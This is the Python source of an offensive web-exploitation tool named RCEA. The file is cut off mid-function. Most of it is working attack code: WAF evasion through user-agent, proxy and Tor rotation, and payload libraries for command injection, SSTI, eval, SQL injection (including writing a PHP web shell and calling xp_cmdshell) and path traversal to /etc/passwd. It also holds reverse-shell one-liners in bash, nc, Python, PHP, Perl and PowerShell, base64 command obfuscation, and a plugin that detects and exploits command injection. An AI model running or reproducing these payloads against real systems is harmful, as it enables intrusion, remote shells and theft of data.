#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
RCEA — Remote Code Execution Anything
Wolfmask Security Team (WST)

Legal disclaimer:
  This tool is intended only for authorized security testing (authorized pentest),
  local labs, CTFs, and education. Use against systems without written permission
  is illegal. The author is not responsible for misuse.
"""

import argparse
import base64
import csv
import hashlib
import json
import os
import random
import re
import signal
import socket
import sqlite3
import string
import sys
import threading
import time
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field, asdict
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, HTTPServer
from typing import Any, Callable, Dict, List, Optional, Tuple

import requests
from bs4 import BeautifulSoup
from rich.console import Console
from rich.panel import Panel
from rich.prompt import Prompt, Confirm
from rich.table import Table
from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn
from rich.syntax import Syntax

from urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

VERSION = "2.0.0"
console = Console()

# ============================================================================
# GLOBAL STATE / CONFIG
# ============================================================================

@dataclass
class Config:
    proxy: Optional[str] = None
    tor: bool = False
    delay: float = 0.0
    threads: int = 1
    timeout: float = 8.0
    verify_ssl: bool = False
    evasion: str = "balanced"        # stealth | balanced | aggressive
    oob_host: Optional[str] = None   # e.g. "abc123.interact.sh" / self-hosted
    user_agent: Optional[str] = None
    log_file: Optional[str] = None
    output_json: Optional[str] = None
    output_csv: Optional[str] = None
    output_md: Optional[str] = None
    db_path: Optional[str] = None
    resume: bool = False
    max_output_bytes: int = 200_000
    follow_redirects: bool = False
    custom_headers: Dict[str, str] = field(default_factory=dict)
    cookies: Dict[str, str] = field(default_factory=dict)
    rate_limit_per_sec: float = 0.0
    verbose: bool = False
    plugin: Optional[str] = None
    method: str = "GET"
    method_explicit: bool = False
    wordlist: Optional[str] = None
    extra_fields: Dict[str, str] = field(default_factory=dict)
    json_body: Optional[str] = None
    content_type: Optional[str] = None
    max_retries: int = 4
    max_backoff: float = 60.0
    adaptive_rate: bool = True
    min_rate_limit: float = 0.2
    max_rate_limit: float = 10.0
    proxy_file: Optional[str] = None
    proxy_list: List[str] = field(default_factory=list)
    skip_waf_findings: bool = True

CONFIG = Config()
RUN_LOCK = threading.Lock()
STOP_EVENT = threading.Event()


# ============================================================================
# LOGGER
# ============================================================================

class Logger:
    def __init__(self, path: Optional[str]):
        self.path = path
        self.fh = None
        if path:
            try:
                self.fh = open(path, "a", encoding="utf-8", errors="replace")
            except Exception as e:
                console.print(f"[red][!] Failed to open log file: {e}[/red]")
                self.fh = None

    def log(self, level: str, msg: str):
        ts = datetime.now(timezone.utc).isoformat(timespec="seconds").replace("+00:00", "Z")
        line = f"[{ts}] [{level}] {msg}"
        if self.fh:
            with RUN_LOCK:
                self.fh.write(line + "\n")
                self.fh.flush()

    def close(self):
        if self.fh:
            self.fh.close()

LOG = Logger(None)


# ============================================================================
# UTIL
# ============================================================================

def rand_str(n: int = 6) -> str:
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def truncate(text: str, limit: int) -> str:
    if text is None:
        return ""
    if len(text) <= limit:
        return text
    return text[:limit] + f"\n... [truncated {len(text) - limit} bytes]"


def safe_print(text: str):
    """Print bytes/str safe for terminal (handle binary)."""
    try:
        if isinstance(text, bytes):
            text = text.decode("utf-8", errors="replace")
        text = re.sub(r"[\x00-\x08\x0b\x0c\x0e-\x1f]", ".", text)
        print(truncate(text, CONFIG.max_output_bytes))
    except Exception as e:
        print(f"[print error: {e}]")


def sha256(s: str) -> str:
    return hashlib.sha256(s.encode("utf-8", errors="replace")).hexdigest()


def throttle():
    if CONFIG.delay > 0:
        time.sleep(CONFIG.delay)
    if CONFIG.rate_limit_per_sec > 0:
        time.sleep(1.0 / CONFIG.rate_limit_per_sec)


def load_endpoint_wordlist(path: Optional[str]) -> Optional[List[str]]:
    """Load endpoint wordlist (one endpoint per line), ignoring blank/comments."""
    if not path:
        return None
    try:
        with open(path, encoding="utf-8") as fh:
            endpoints: List[str] = []
            for raw in fh:
                line = raw.strip()
                if not line or line.startswith("#"):
                    continue
                if not line.startswith("/"):
                    line = "/" + line
                endpoints.append(line)
            return endpoints or None
    except OSError as e:
        console.print(f"[red][!] Failed to read wordlist {path}: {e}[/red]")
        return None


def load_targets(path: str) -> List[str]:
    """Load target URLs, ignoring blank lines and comments (including indented)."""
    targets: List[str] = []
    with open(path, encoding="utf-8") as fh:
        for raw in fh:
            line = raw.strip()
            if not line or line.startswith("#"):
                continue
            targets.append(line)
    return targets


def build_proxies() -> Optional[Dict[str, str]]:
    p = CONFIG.proxy
    if CONFIG.tor and not p:
        p = "socks5h://127.0.0.1:9050"
    if not p and CONFIG.proxy_list:
        p = random.choice(CONFIG.proxy_list)
    if not p:
        return None
    return {"http": p, "https": p}


# ============================================================================
# HTTP CLIENT (unified)
# ============================================================================

class HttpClient:
    UA_POOL = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 "
        "(KHTML, like Gecko) Version/17.4 Safari/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) "
        "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
    ]

    BLOCK_PATTERNS = [
        "just a moment",
        "attention required",
        "access denied",
        "cf-chl-",
        "cloudflare",
        "checking your browser",
        "enable javascript and cookies",
        "__cf_chl_",
        "ray id",
    ]

    def __init__(self):
        self.session = requests.Session()
        self.session.verify = CONFIG.verify_ssl
        self.session.proxies = build_proxies() or {}
        self.session.max_redirects = 5
        self._ua_idx = 0
        self._apply_identity()

    def _apply_identity(self):
        if CONFIG.user_agent:
            ua = CONFIG.user_agent
        elif CONFIG.evasion == "stealth":
            ua = self.UA_POOL[self._ua_idx % len(self.UA_POOL)]
            self._ua_idx += 1
        else:
            ua = self.UA_POOL[0]

        # manual header order (Cloudflare fingerprint ordering)
        self.session.headers.clear()
        self.session.headers.update({
            "User-Agent": ua,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Accept-Encoding": "gzip, deflate, br",
            "Upgrade-Insecure-Requests": "1",
            "Sec-Fetch-Dest": "document",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-Site": "none",
            "Sec-Fetch-User": "?1",
            "Connection": "keep-alive",
        })
        if CONFIG.custom_headers:
            self.session.headers.update(CONFIG.custom_headers)
        if CONFIG.cookies:
            self.session.cookies.update(CONFIG.cookies)

    def _rotate_proxy(self):
        if not CONFIG.proxy_list:
            return
        p = random.choice(CONFIG.proxy_list)
        self.session.proxies = {"http": p, "https": p}
        if CONFIG.verbose:
            console.print(f"[dim]  proxy → {p}[/dim]")

    @classmethod
    def is_blocked(cls, resp: requests.Response) -> Optional[str]:
        """Return reason string if response is a WAF/CF block, else None."""
        h = {k.lower(): v for k, v in resp.headers.items()}
        if resp.status_code == 429:
            return f"rate_limit (Retry-After={h.get('retry-after', '?')})"
        if resp.status_code == 503 and ("cloudflare" in h.get("server", "").lower()
                                        or "cf-ray" in h):
            return "cloudflare_503"
        if resp.status_code == 403:
            body = (resp.text or "")[:3000].lower()
            for p in cls.BLOCK_PATTERNS:
                if p in body:
                    return f"waf_403 ({p})"
            if "cf-ray" in h:
                return "waf_403_cf"
        if resp.status_code == 200:
            body = (resp.text or "")[:3000].lower()
            for p in cls.BLOCK_PATTERNS:
                if p in body:
                    return f"challenge_200 ({p})"
        return None

    def request(self, method: str, url: str, **kw) -> requests.Response:
        kw.setdefault("timeout", CONFIG.timeout)
        kw.setdefault("allow_redirects", CONFIG.follow_redirects)

        # jitter / delay / rate limit
        if CONFIG.evasion == "stealth":
            time.sleep(random.uniform(0.3, 1.5))
        throttle()

        if CONFIG.verbose:
            console.print(f"[dim]→ {method} {url} {kw}[/dim]")

        last = None
        r = None
        retries = max(1, int(CONFIG.max_retries))
        for attempt in range(1, retries + 1):
            try:
                r = self.session.request(method, url, **kw)
            except requests.RequestException as e:
                last = e
                LOG.log("NET", f"{method} {url} attempt {attempt}: {e}")
                if attempt < retries:
                    time.sleep(min(2 ** attempt, CONFIG.max_backoff))
                    self._apply_identity()  # rotate UA
                    if CONFIG.proxy_list:
                        self._rotate_proxy()
                    continue
                raise

            block = self.is_blocked(r)
            if not block:
                # success — reset adaptive rate
                if CONFIG.adaptive_rate:
                    CONFIG.rate_limit_per_sec = min(
                        CONFIG.rate_limit_per_sec * 1.05,
                        CONFIG.max_rate_limit
                    )
                return r

            # blocked — adaptive slowdown + backoff
            LOG.log("BLOCK", f"{method} {url} attempt {attempt}: {block}")
            if CONFIG.verbose:
                console.print(f"[yellow]⚠ WAF block: {block} (attempt {attempt}/{retries})[/yellow]")

            if CONFIG.adaptive_rate:
                CONFIG.rate_limit_per_sec = max(
                    CONFIG.rate_limit_per_sec * 0.5,
                    CONFIG.min_rate_limit
                )

            # Retry-After header
            retry_after = 0
            try:
                retry_after = float(r.headers.get("Retry-After", 0))
            except (ValueError, TypeError):
                pass

            if attempt < retries:
                if retry_after > 0:
                    sleep_s = min(retry_after, CONFIG.max_backoff)
                else:
                    sleep_s = min(2 ** attempt, CONFIG.max_backoff)
                sleep_s = max(0.0, sleep_s)
                if CONFIG.verbose:
                    console.print(f"[dim]  sleeping {sleep_s:.1f}s...[/dim]")
                time.sleep(sleep_s)
                self._apply_identity()  # rotate UA + header
                # rotate proxy if configured
                if CONFIG.proxy_list:
                    self._rotate_proxy()
                continue
            return r  # exhausted — return last response

        if last:
            raise last
        if r is not None:
            return r
        raise requests.RequestException(f"request failed after {retries} retries")

# ============================================================================
# PAYLOAD LIBRARY
# ============================================================================

class Payloads:
    """Payload library per-OS, per-language, evasion."""

    # OS-specific command execution
    CMD = {
        "linux": {
            "probe": "id",
            "probe2": "whoami; hostname",
            "semicolon": "127.0.0.1; {cmd}",
            "dollar": "127.0.0.1$( {cmd} )",
            "pipe": "127.0.0.1|{cmd}",
            "and": "127.0.0.1&&{cmd}",
            "newline": "127.0.0.1\n{cmd}",
            "backtick": "127.0.0.1`{cmd}`",
            "ifs_bypass": "127.0.0.1;{c}at${IFS}/etc/passwd",
            "brace_bypass": "127.0.0.1;{cat,/etc/passwd}",
            "quote_bypass": "127.0.0.1;c'a't' /etc/passwd",
        },
        "windows": {
            "probe": "whoami",
            "probe2": "whoami & hostname",
            "and": "127.0.0.1 & {cmd}",
            "or": "127.0.0.1 || {cmd}",
            "pipe": "127.0.0.1 | {cmd}",
            "comspec": "127.0.0.1 & %COMSPEC% /c {cmd}",
            "powershell": "127.0.0.1 & powershell -NoP -NonI -W Hidden -Command {cmd}",
        },
    }

    # Language eval payloads
    EVAL = {
        "python": {
            "probe": "1+1",
            "exec": "__import__('os').popen('{cmd}').read()",
            "exec2": "eval(compile('import os;os.popen(\"{cmd}\").read()','x','exec'))",
        },
        "php": {
            "probe": "1+1",
            "exec": "system('{cmd}')",
            "exec2": "`{cmd}`",
            "exec3": "shell_exec('{cmd}')",
        },
        "node": {
            "probe": "1+1",
            "exec": "require('child_process').execSync('{cmd}').toString()",
        },
        "ruby": {
            "probe": "1+1",
            "exec": "`{cmd}`",
            "exec2": "system('{cmd}')",
        },
        "java": {
            "probe": "1+1",
            "exec": "T(java.lang.Runtime).getRuntime().exec('{cmd}').getInputStream()",
        },
    }

    # SSTI probes
    SSTI = {
        "jinja2": {
            "probe": "{{7*7}}",
            "expect": "49",
            "exec": "{{ cycler.__init__.__globals__.os.popen('{cmd}').read() }}",
        },
        "twig": {
            "probe": "{{7*7}}",
            "expect": "49",
            "exec": "{{ ['{cmd}']|filter('system')|join }}",
        },
        "freemarker": {
            "probe": "${7*7}",
            "expect": "49",
            "exec": "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"{cmd}\")}",
        },
        "spel": {
            "probe": "${7*7}",
            "expect": "49",
            "exec": "T(java.lang.Runtime).getRuntime().exec('{cmd}')",
        },
        "velocity": {
            "probe": "#set($x=7*7)$x",
            "expect": "49",
            "exec": "#set($x=''.class.forName('java.lang.Runtime').getRuntime().exec('{cmd}'))$x",
        },
    }

    # SQLi
    SQLI = {
        "mysql": {
            "probe": "1' AND '1'='1",
            "probe_false": "1' AND '1'='2",
            "rce_file": "1' UNION SELECT '<?php system($_GET[\"c\"]); ?>' INTO OUTFILE '/var/www/html/shell.php'-- -",
            "rce_ext": "1' UNION SELECT 1,2,3 INTO OUTFILE '/var/www/html/shell.php' LINES TERMINATED BY 0x3c3f7068702073797374656d28245f4745545b2763275d293b203f3e-- -",
        },
        "mssql": {
            "probe": "1' AND 1=1--",
            "probe_false": "1' AND 1=2--",
            "rce": "1'; EXEC xp_cmdshell '{cmd}'--",
        },
        "postgres": {
            "probe": "1' AND 1=1--",
            "probe_false": "1' AND 1=2--",
            "rce": "1'; COPY (SELECT '') TO PROGRAM '{cmd}'--",
        },
    }

    # LFI / path traversal
    LFI = {
        "linux": [
            "../../../../etc/passwd",
            "....//....//....//....//etc/passwd",
            "..%2f..%2f..%2f..%2fetc%2fpasswd",
            "/etc/passwd",
            "php://filter/convert.base64-encode/resource=index.php",
        ],
        "windows": [
            "..\\..\\..\\..\\Windows\\win.ini",
            "C:\\Windows\\win.ini",
        ],
        "markers": ["root:", "[fonts]", "daemon:"],
        "log_poison_locations": [
            "/var/log/apache2/access.log",
            "/var/log/nginx/access.log",
            "/var/log/httpd/access_log",
            "/var/log/auth.log",
            "/proc/self/environ",
        ],
    }

    # Deserialization probes (non-destructive detection)
    DESER = {
        "python_pickle": {
            "marker": "c__builtin__\neval\n(S'1+1'\ntR.",
            "detect": "2",
        },
        "java": {
            "marker": "rO0ABXQABHRlc3Q=",  # base64 "test"
            "detect": "ClassCastException",
        },
        "php": {
            "marker": 'O:8:"stdClass":0:{}',
            "detect": "__PHP_Incomplete_Class",
        },
    }

    # Reverse shell one-liners (for post-exploit)
    REVERSE_SHELL = {
        "bash": "bash -i >& /dev/tcp/{host}/{port} 0>&1",
        "nc": "nc -e /bin/sh {host} {port}",
        "python": "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{host}\",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
        "php": "php -r '$sock=fsockopen(\"{host}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
        "perl": "perl -e 'use Socket;$i=\"{host}\";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'",
        "powershell": "powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$c=New-Object System.Net.Sockets.TCPClient('{host}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String );$sb2=$sb+'PS '+$pwd+'> ';$sb3=[System.Text.Encoding]::ASCII.GetBytes($sb2);$s.Write($sb3,0,$sb3.Length);$s.Flush()};\"",
    }

    @staticmethod
    def evade(cmd: str, profile: str = "balanced") -> str:
        """Apply evasion to a command string."""
        if profile == "stealth":
            # use ${IFS} instead of spaces, case toggle
            return cmd.replace(" ", "${IFS}")
        if profile == "aggressive":
            # wrap with base64 decode
            b64 = base64.b64encode(cmd.encode()).decode()
            return f"echo {b64}|base64 -d|bash"
        return cmd


# ============================================================================
# DETECTION UTILS (baseline, differential, time-based, OOB)
# ============================================================================

class Verifier:
    """Baseline + differential + time-based + OOB detection helpers."""

    def __init__(self, http: HttpClient):
        self.http = http
        self.baseline_cache: Dict[str, Tuple[int, str, str]] = {}

    def baseline(self, url: str, method: str = "GET", **kw) -> Tuple[int, str, str]:
        """Cache baseline (status, body, sha256)."""
        key = f"{method}:{url}:{kw.get('params')}:{kw.get('data')}"
        if key in self.baseline_cache:
            return self.baseline_cache[key]
        try:
            r = self.http.request(method, url, **kw)
            body = r.text or ""
            h = sha256(body)
            self.baseline_cache[key] = (r.status_code, body, h)
            return self.baseline_cache[key]
        except requests.RequestException as e:
            return (0, f"ERR:{e}", "")

    def diff(self, base: Tuple[int, str, str], test: requests.Response) -> bool:
        """Return True if response meaningfully differs from baseline."""
        if base[0] == 0:
            return False
        if test.status_code != base[0]:
            return True
        tb = test.text or ""
        if sha256(tb) == base[2]:
            return False
        # length delta > 5%
        if base[1] and abs(len(tb) - len(base[1])) / max(len(base[1]), 1) > 0.05:
            return True
        # new content marker
        if len(tb) > len(base[1]) + 10:
            return True
        return False

    def time_based(self, url: str, method: str, payload_key: str, payload_val: str,
                   delay_cmd: str = "sleep 5", **kw) -> bool:
        """Return True if response delayed ~5s vs baseline (respects request config)."""
        method = (method or "GET").upper()
        headers = dict(kw.pop("headers", {}) or {})
        if CONFIG.content_type:
            headers["Content-Type"] = CONFIG.content_type
        extras = dict(CONFIG.extra_fields)
        base_kw = dict(kw)
        test_kw = dict(kw)

        if method == "GET":
            base_params = dict(base_kw.get("params") or {})
            base_params.update(extras)
            test_params = dict(base_params)
            test_params[payload_key] = payload_val
            base_kw["params"] = base_params
            test_kw["params"] = test_params
        elif CONFIG.json_body:
            try:
                base_body = json.loads(CONFIG.json_body)
            except json.JSONDecodeError:
                base_body = {}
            if not isinstance(base_body, dict):
                base_body = {}
            test_body = dict(base_body)
            test_body[payload_key] = payload_val
            base_kw["json"] = base_body
            test_kw["json"] = test_body
            headers.setdefault("Content-Type", "application/json")
        else:
            base_data = dict(base_kw.get("data") or {})
            base_data.update(extras)
            test_data = dict(base_data)
            test_data[payload_key] = payload_val
            base_kw["data"] = base_data
            test_kw["data"] = test_data

        if headers:
            base_kw["headers"] = headers
            test_kw["headers"] = dict(headers)

        try:
            t0 = time.monotonic()
            self.http.request(method, url, **base_kw)
            t_base = time.monotonic() - t0
        except requests.RequestException:
            return False

        try:
            t0 = time.monotonic()
            self.http.request(method, url, **test_kw)
            t_test = time.monotonic() - t0
        except requests.RequestException:
            return False

        return (t_test - t_base) > 3.5

    def oob(self, payload: str) -> bool:
        """OOB check via user-provided callback host (not automatic)."""
        if not CONFIG.oob_host:
            return False
        # if payload contains oob_host and we got a hit file/log → check
        # Here we just return True if payload contains oob_host and CONFIG.oob_host set
        # Real OOB requires callback server; user must verify via their listener
        return CONFIG.oob_host in payload


# ============================================================================
# FINDING / REPORTING
# ============================================================================

@dataclass
class Finding:
    target: str
    endpoint: str
    vector: str          # e.g. cmd_ping, eval, ssti, lfi, sqli, deser
    param: str
    payload: str
    evidence: str
    severity: str = "high"
    timestamp: str = field(default_factory=lambda: datetime.now(timezone.utc).isoformat())


def _is_sensitive_key(name: str) -> bool:
    low = name.lower()
    return any(tok in low for tok in (
        "auth", "cookie", "token", "secret", "password", "passwd", "key", "session"
    ))


def _redact_url(url: Optional[str]) -> Optional[str]:
    if not url:
        return url
    try:
        p = urllib.parse.urlsplit(url)
        if p.username is None and p.password is None:
            return url
        host = p.hostname or ""
        if p.port:
            host = f"{host}:{p.port}"
        netloc = f"***@{host}"
        return urllib.parse.urlunsplit((p.scheme, netloc, p.path, p.query, p.fragment))
    except Exception:
        return "***"


def _redacted_config() -> Dict[str, Any]:
    cfg = asdict(CONFIG)
    if cfg.get("cookies"):
        cfg["cookies"] = {k: "***" for k in cfg["cookies"]}
    if cfg.get("custom_headers"):
        cfg["custom_headers"] = {
            k: ("***" if _is_sensitive_key(k) else v)
            for k, v in cfg["custom_headers"].items()
        }
    if cfg.get("extra_fields"):
        cfg["extra_fields"] = {
            k: ("***" if _is_sensitive_key(k) else v)
            for k, v in cfg["extra_fields"].items()
        }
    if cfg.get("proxy"):
        cfg["proxy"] = _redact_url(cfg["proxy"])
    if cfg.get("proxy_list"):
        cfg["proxy_list"] = [_redact_url(p) for p in cfg["proxy_list"]]
    return cfg


class Reporter:
    def __init__(self):
        self.findings: List[Finding] = []
        self.scan_log: List[Dict[str, Any]] = []

    def add(self, f: Finding):
        with RUN_LOCK:
            self.findings.append(f)
        LOG.log("FINDING", f"{f.vector} | {f.endpoint} | {f.param}")

    def to_json(self, path: str):
        data = {
            "version": VERSION,
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "config": _redacted_config(),
            "findings": [asdict(f) for f in self.findings],
        }
        with open(path, "w", encoding="utf-8") as fh:
            json.dump(data, fh, indent=2, ensure_ascii=False)

    def to_csv(self, path: str):
        with open(path, "w", encoding="utf-8", newline="") as fh:
            w = csv.DictWriter(fh, fieldnames=[
                "target", "endpoint", "vector", "param", "payload",
                "evidence", "severity", "timestamp"
            ])
            w.writeheader()
            for f in self.findings:
                w.writerow(asdict(f))

    def to_md(self, path: str):
        lines = [
            f"# RCEA Scan Report — {datetime.utcnow().isoformat()}",
            "",
            f"Version: {VERSION}",
            f"Findings: {len(self.findings)}",
            "",
            "| # | Target | Endpoint | Vector | Param | Severity |",
            "|---|--------|----------|--------|-------|----------|",
        ]
        for i, f in enumerate(self.findings, 1):
            lines.append(
                f"| {i} | `{f.target}` | `{f.endpoint}` | {f.vector} | "
                f"`{f.param}` | {f.severity} |"
            )
        lines.append("")
        for i, f in enumerate(self.findings, 1):
            lines.append(f"## Finding #{i} — {f.vector}")
            lines.append(f"- Endpoint: `{f.endpoint}`")
            lines.append(f"- Param: `{f.param}`")
            lines.append(f"- Payload: `{f.payload}`")
            lines.append(f"- Evidence: `{f.evidence[:500]}`")
            lines.append("")
        with open(path, "w", encoding="utf-8") as fh:
            fh.write("\n".join(lines))

    def print_table(self):
        t = Table(title="Findings")
        t.add_column("#", justify="center", style="dim")
        t.add_column("Endpoint", style="cyan")
        t.add_column("Vector", style="yellow")
        t.add_column("Param", style="green")
        t.add_column("Severity", style="red")
        for i, f in enumerate(self.findings, 1):
            t.add_row(str(i), f.endpoint, f.vector, f.param, f.severity)
        console.print(t)


REPORTER = Reporter()


# ============================================================================
# SQLITE STATE (resume support)
# ============================================================================

class StateDB:
    def __init__(self, path: str):
        self.path = path
        self.lock = threading.RLock()
        self.conn = sqlite3.connect(path, check_same_thread=False)
        self._init()

    def _init(self):
        with self.lock:
            cur = self.conn.cursor()
            cur.execute("""
                CREATE TABLE IF NOT EXISTS scans (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    target TEXT, endpoint TEXT, vector TEXT,
                    param TEXT, payload TEXT, evidence TEXT,
                    severity TEXT, timestamp TEXT, done INTEGER DEFAULT 1
                )
            """)
            cur.execute("""
                CREATE TABLE IF NOT EXISTS queue (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    target TEXT, endpoint TEXT, param TEXT, vector TEXT, done INTEGER DEFAULT 0
                )
            """)
            self.conn.commit()

    def add_finding(self, f: Finding):
        with self.lock:
            cur = self.conn.cursor()
            cur.execute(
                "INSERT INTO scans (target,endpoint,vector,param,payload,evidence,severity,timestamp) "
                "VALUES (?,?,?,?,?,?,?,?)",
                (f.target, f.endpoint, f.vector, f.param, f.payload, f.evidence, f.severity, f.timestamp)
            )
            self.conn.commit()

    def load_findings(self) -> List[Finding]:
        with self.lock:
            cur = self.conn.cursor()
            cur.execute(
                "SELECT target,endpoint,vector,param,payload,evidence,severity,timestamp "
                "FROM scans ORDER BY id"
            )
            findings = []
            for row in cur.fetchall():
                findings.append(Finding(
                    target=row[0], endpoint=row[1], vector=row[2], param=row[3],
                    payload=row[4], evidence=row[5], severity=row[6], timestamp=row[7],
                ))
            return findings

    def add_queue(self, target: str, endpoint: str, param: str, vector: str):
        with self.lock:
            cur = self.conn.cursor()
            cur.execute(
                "SELECT id FROM queue WHERE target=? AND endpoint=? AND param=? "
                "AND vector=? AND done=0",
                (target, endpoint, param, vector)
            )
            row = cur.fetchone()
            if row:
                return row[0]
            cur.execute(
                "INSERT INTO queue (target,endpoint,param,vector) VALUES (?,?,?,?)",
                (target, endpoint, param, vector)
            )
            self.conn.commit()
            return cur.lastrowid

    def pop_queue(self):
        with self.lock:
            cur = self.conn.cursor()
            cur.execute("SELECT id,target,endpoint,param,vector FROM queue WHERE done=0 ORDER BY id LIMIT 1")
            row = cur.fetchone()
            if not row:
                return None
            return {"id": row[0], "target": row[1], "endpoint": row[2], "param": row[3], "vector": row[4]}

    def mark_done(self, qid: int):
        with self.lock:
            cur = self.conn.cursor()
            cur.execute("UPDATE queue SET done=1 WHERE id=?", (qid,))
            self.conn.commit()

    def close(self):
        with self.lock:
            self.conn.close()


STATE_DB: Optional[StateDB] = None


# ============================================================================
# PLUGIN INTERFACE
# ============================================================================

class BasePlugin:
    name = "base"
    vector = "base"
    ENDPOINTS: List[str] = []
    PARAMS: List[str] = []

    def __init__(self, http: HttpClient, verifier: Verifier,
                 endpoints: Optional[List[str]] = None,
                 params: Optional[List[str]] = None):
        self.http = http
        self.verifier = verifier
        self.endpoints = list(endpoints) if endpoints else list(self.ENDPOINTS)
        self.params = list(params) if params else list(self.PARAMS)
        self._restricted = endpoints is not None or params is not None

    def detect(self, target: str) -> List[Finding]:
        raise NotImplementedError

    def detect_url(self, url: str, param: str = "host") -> List[Finding]:
        """Generic single-endpoint scan: reuse plugin detect for exact URL+param."""
        old_endpoints, old_params, old_restricted = (
            self.endpoints, self.params, self._restricted
        )
        self.endpoints = [""]
        self.params = [param]
        self._restricted = True
        try:
            return self.detect(url)
        finally:
            self.endpoints, self.params, self._restricted = (
                old_endpoints, old_params, old_restricted
            )

    def exploit(self, finding: Finding, cmd: str) -> str:
        raise NotImplementedError

    def _build_request(self, param: str, payload: str,
                       extra_headers: Optional[Dict[str, str]] = None,
                       extra_params: Optional[Dict[str, str]] = None,
                       method: Optional[str] = None) -> Tuple[str, Dict[str, Any]]:
        headers = dict(extra_headers or {})
        if CONFIG.content_type:
            headers["Content-Type"] = CONFIG.content_type

        req_method = (method or CONFIG.method or "GET").upper()
        extras = dict(CONFIG.extra_fields)
        if extra_params:
            extras.update(extra_params)

        if req_method == "GET":
            params = dict(extras)
            params[param] = payload
            return req_method, {"params": params, "headers": headers}

        if CONFIG.json_body:
            try:
                body = json.loads(CONFIG.json_body)
            except json.JSONDecodeError:
                body = {}
            if not isinstance(body, dict):
                body = {}
            if extra_params:
                body.update(extra_params)
            body[param] = payload
            headers.setdefault("Content-Type", "application/json")
            return req_method, {"json": body, "headers": headers}

        data = dict(extras)
        data[param] = payload
        return req_method, {"data": data, "headers": headers}

    def _send(self, url: str, param: str, payload: str,
              extra_headers: Optional[Dict[str, str]] = None,
              extra_params: Optional[Dict[str, str]] = None,
              method: Optional[str] = None) -> requests.Response:
        """Send payload via configured method (GET/POST/PUT/PATCH/DELETE)."""
        req_method, kwargs = self._build_request(
            param, payload,
            extra_headers=extra_headers,
            extra_params=extra_params,
            method=method,
        )
        return self.http.request(req_method, url, **kwargs)
        
# ============================================================================
# PLUGIN: CMD INJECTION (GET / POST / HEADER / COOKIE)
# ============================================================================

class CmdInjectionPlugin(BasePlugin):
    name = "cmdinj"
    vector = "cmd_injection"

    ENDPOINTS = ["/ping", "/nslookup", "/cmd", "/exec", "/api/ping", "/api/exec"]
    PARAMS = ["host", "domain", "ip", "target", "addr", "cmd", "query", "q"]

    @staticmethod
    def _strip_html(body: str) -> str:
        soup = BeautifulSoup(body or "", "html.parser")
        pre = soup.find("pre")
        return pre.get_text().strip() if pre else (body or "").strip()

    def detect(self, target: str) -> List[Finding]:
        findings = []
        base = target.rstrip("/")
        method = (CONFIG.method or "GET").upper()
        vector = f"cmd_ping_{method.lower()}"
        for ep in self.endpoints:
            url = base + ep
            for param in self.params:
                try:
                    r = self._send(url, param, "127.0.0.1;id")
                    if HttpClient.is_blocked(r):
                        continue
                    txt = self._strip_html(r.text)
                    if "uid=" in txt and "gid=" in txt:
                        findings.append(Finding(
                            target=target, endpoint=url,
                            vector=vector, param=param,
                            payload="127.0.0.1;id", evidence=txt[:300],
                        ))
                        continue
                    if self.verifier.time_based(url, method, param, "127.0.0.1;sleep 5"):
                        findings.append(Finding(
                            target=target, endpoint=url,
                            vector=f"{vector}_blind", param=param,
                            payload="127.0.0.1;sleep 5", evidence="time-based",
                        ))
                except requests.RequestException:
                    pass
        return findings

    def detect_url(self, url: str, param: str = "host") -> List[Finding]:
        """Scan a specific URL — uses --method + --param from the CLI."""
        findings = []
        method = (CONFIG.method or "GET").upper()
        vector = f"cmd_ping_{method.lower()}"
        try:
            r = self._send(url, param, "127.0.0.1;id")
            if HttpClient.is_blocked(r):
                return findings
            txt = self._strip_html(r.text)
            if "uid=" in txt and "gid=" in txt:
                findings.append(Finding(
                    target=url, endpoint=url,
                    vector=vector, param=param,
                    payload="127.0.0.1;id", evidence=txt[:300],
                ))
                return findings
            if self.verifier.time_based(url, method, param, "127.0.0.1;sleep 5"):
                findings.append(Finding(
                    target=url, endpoint=url,
                    vector=f"{vector}_blind", param=param,
                    payload="127.0.0.1;sleep 5", evidence="time-based",
                ))
        except requests.RequestException:
            pass
        return findings

    def exploit(self, finding: Finding, cmd: str) -> str:
        cmd = Payloads.evade(cmd, CONFIG.evasion)
        try:
            if finding.vector == "cmd_ping_json":
                r = self.http.request("POST", finding.endpoint,
                                      json={"cmd": cmd, "host": f"127.0.0.1;{cmd}"})
                return self._strip_html(r.text)
            if finding.vector == "cmd_ping_header":
